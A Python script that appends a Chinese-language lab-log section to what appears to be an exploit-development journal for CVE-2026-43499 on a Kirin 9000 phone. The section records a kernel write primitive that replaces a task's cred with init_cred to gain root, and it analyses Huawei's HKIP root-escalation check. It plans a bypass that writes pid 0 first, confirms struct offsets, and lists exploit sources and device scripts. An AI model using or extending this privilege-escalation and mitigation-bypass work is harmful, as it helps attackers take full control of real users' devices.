#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Append section 91 (first device run of the round-90 batch) to the master log."""
import io

P = r'E:\Kirin9000-43499\work\cve-2026-43499-revisit.md'

TEXT = '''
## §91 第 91 轮：上机验证 —— **写原语第一次真的落地**，撞上 HKIP 的 xid 检查

第 90 轮的代码（零窗轮转 + TIF 缓解 + 叶形臂 + A 路线 + SELinux 通道）在
NOP-AN00 上实测。结论一句话：**`success=1` 但目标不变的病根就是 fake lock 复用**，
换成每笔新零窗后 `cred=&init_cred` 当场落地，随后的崩溃点从“写没执行”变成了
“HKIP 抓人”。

### 91.1 硬证据：零窗轮转 + 落地

```
zero window index=0 addr=ffffff8003da7000
zero window index=1 addr=ffffff8003da7020
zero window index=2 addr=ffffff8003da7040
zero window index=3 addr=ffffff8003da7060
stamp: pc=ffffff80037848d0 right=0 left=ffffff801a9935c0 task=… lock=ffffff8003da7060
L5 crb: write_ok=1 want=0xffffff80037848d0 readback=0x037848d0037848d0
```

`index` 逐笔递增、`stamp … lock=` 跟着走 ⇒ 零窗真的换地址了。
readback 两个半字相同是 `kread32` 的第二次 plant 落空（老毛病，见 §91.5），
但 pstore 给了铁证：

```
[pid:14554,cpu4,ghostleaf_01234] UID root escalation!
kernel BUG at platform_source/see/drivers/hhee/hkip/critdata.c:156!
pc : hkip_check_xid_root+0x124/0x130
Call trace: hkip_check_xid_root ← copy_process+0x370 ← kernel_clone ← __arm64_sys_clone
```

⇒ `cred` 那笔 store **执行了**（uid 变 0），HKIP 在**下一次 fork** 时抓到并 panic。
这是全项目第一次越过“写不执行”这道墙。

### 91.2 HKIP 源码（Kirin 9000 树）给出的机制

`platform_source/see/drivers/hhee/hkip/critdata.c`：

```c
int hkip_check_xid_root(void) { return hkip_check_uid_root() ?: hkip_check_gid_root(); }

int hkip_check_uid_root(void) {
        if (hkip_get_current_bit(hkip_uid_root_bits, true))   /* pid==0 ⇒ 默认 true */
                return 0;
        creds = (struct cred *)current_cred();
        if (unlikely(hkip_compute_uid_root(creds) || uid_eq(creds->fsuid, GLOBAL_ROOT_UID))) {
                pr_alert("UID root escalation!\\n");
                force_sig(SIGKILL);          /* 我们的核在 force_sig 之后 BUG() 掉 */
                return -EPERM;
        }
        return 0;
}

static bool hkip_compute_uid_root(const struct cred *creds) {
        return uid_eq(creds->uid, GLOBAL_ROOT_UID) || uid_eq(creds->euid, …) ||
               uid_eq(creds->suid, …) || !cap_isclear(creds->cap_inheritable) ||
               !cap_isclear(creds->cap_permitted);
}
```

关键点：

1. 位图 `hkip_uid_root_bits` / `hkip_gid_root_bits` 是**按 pid 索引的缓存**，
   每次 `commit_creds` 走 `hkip_update_xid_root()` 更新；
   `cred` 指针被我们直接换掉时**不会**更新 → 缓存与现实不符 → 抓。
2. `hkip_get_current_bit(bits, true)` 在 `task_pid_nr()==0` 时返回默认 `true`
   ⇒ **pid 0 是合法旁路**（与 nova6 记录一致），但必须在 cred 之前落。
3. `cap_inheritable` / `cap_permitted` 非空**也算 root** —— 这条以前不知道，
   意味着任何带 cap 的 cred 同样会被抓。

### 91.3 顺序必须换成 pid0 → cred

上一轮把 cred 放前面是为了“判读分两步”，但 HKIP 的位缓存让这个顺序自相矛盾：
cred 一落、位还是 0，中间任何 `copy_process()` 都直接 panic（本次就是 fork 触发的）。
⇒ 新开关 `GLK_PID0_FIRST`：先写 `task+0x640 = 0xffffff8000000000`
（低 32 位=0 ⇒ pid 0，高半截写进相邻字段但可接受），再写 `cred=&init_cred`。

### 91.4 叶形零写臂的两次失败（本轮定位到根因）

| 形状 | 结果 | 原因 |
|---|---|---|
| `pc=(T-8)\|1`（黑） | 崩 `rt_mutex_adjust_prio_chain+0x1f8` NULL deref | 黑 ⇒ `rebalance=parent` ⇒ `__rb_erase_color()` 解引用兄弟节点 |
| `pc=T-8`（红，GOT-W29 形状） | 不崩，但 `comm_len=15`（没写进去）；再用 `T-0x10` 时第三笔挂死 | `__rb_change_child()` 的分支取决于 `*(T-8)==node`，我们的节点没进过树 ⇒ 落到 `parent->rb_right`，`T-0x10` 那一版会写到 `T-0x10`/`T-0x18`（撞 slab 元数据） |

### 91.5 值臂做“零写”也不行（新失败模式）

想用值臂写 0（`pc=0, left=T`）：`__rb_change_child()` 的 `parent==NULL` 分支把
`root->rb_node = T`，随后 `rt_mutex_enqueue()` 把 T 当节点走，读到 comm 的 ASCII
当指针：

```
Unable to handle kernel paging request at virtual address 0034333231305fae   ← "._01234"
pc : rt_mutex_adjust_prio_chain+0x5b8
```

⇒ 零写没有安全形状，A 路线的“清 cred id 字段”暂时搁置；L5 走 pid0 + init_cred 组合。

### 91.6 kread 的可用性终于可判

`kread64` 加了“两个半字相同就重读”的重试，A 路线再加一层语义校验
（读 `cred+4` 必须等于 2000）：

```
L5 a: cred try 1 ptr=0xffffff880d1a8b40 cred_uid=2000
L5 a: task=0xffffff825f9edb80 cred=0xffffff880d1a8b40
```

⇒ `task->cred` 偏移 **0x800 与 cred->uid 偏移 0x04 双双确认**（第一次在有校验的情况下拿到真指针）。

### 91.7 本轮产物

| 文件 | 内容 |
|---|---|
| `src/core/route/select_stack_route.cpp` | 零窗轮转、TIF 缓解、叶形臂（红 pc、-0x10） |
| `src/core/session/backend/cve_2026_43499_backend.cpp` | `GLK_PID0_FIRST`、kread 重试、A 路线（comm 标定 + cred 校验）、SELinux 通道、值零写 |
| `src/core/session/victim_process.cpp` | victim `S` 命令（setresuid/setresgid + errno 回报） |
| `_work/dev/l5_round90.sh` / `l5_a_route.sh` / `l5_selinux.sh` / `l5_pid0_first.sh` / `sweep_pid0.ps1` | 真机脚本 |
'''

s = io.open(P, encoding='utf-8').read()
assert '## §91' not in s
io.open(P, 'w', encoding='utf-8', newline='\n').write(s.rstrip('\n') + '\n' + TEXT)
print('appended 91')
